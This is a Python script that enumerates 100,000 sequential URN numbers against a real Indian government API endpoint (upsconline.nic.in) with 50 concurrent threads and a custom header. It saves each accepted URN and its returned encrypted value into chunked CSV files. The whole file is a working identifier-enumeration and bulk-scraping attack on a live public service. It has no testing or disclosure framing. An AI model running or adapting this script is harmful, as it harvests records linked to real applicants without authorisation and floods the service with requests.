



import csv
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock

START = 270000000000
END = 270000099999
MAX_WORKERS = 50
CHUNK_SIZE = 10000   # create new file per 10k entries

URL_TEMPLATE = "https://upsconline.nic.in/ngrp_api/doclib/V1/Encryption/{}"
HEADERS = {"accept": "application/json", "canary":"upsc-canary"}

session = requests.Session()
lock = Lock()

def process_urn(urn):
    url = URL_TEMPLATE.format(urn)
    try:
        response = session.post(url, headers=HEADERS, data="")
        data = response.json()
        if data.get("status") is True:
            return urn, data.get("response", "")
    except Exception as e:
        print(f"Error for URN {urn}: {e}")
    return None

def get_csv_filename(chunk_index):
    return f"urn_output_{chunk_index}.csv"

current_chunk = 1
current_file = None
writer = None
count = 0

with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
    futures = {executor.submit(process_urn, urn): urn for urn in range(START, END + 1)}

    for future in as_completed(futures):
        result = future.result()
        if result:
            urn, encrypted = result

            with lock:
                if count % CHUNK_SIZE == 0:
                    if current_file:
                        current_file.close()
                    current_file = open(get_csv_filename(current_chunk), "w", newline="")
                    writer = csv.writer(current_file)
                    writer.writerow(["URN", "EncryptedValue"])
                    #print(f"📁 New file created: {get_csv_filename(current_chunk)}")
                    current_chunk += 1

                writer.writerow([urn, encrypted])
                count += 1

if current_file:
    current_file.close()



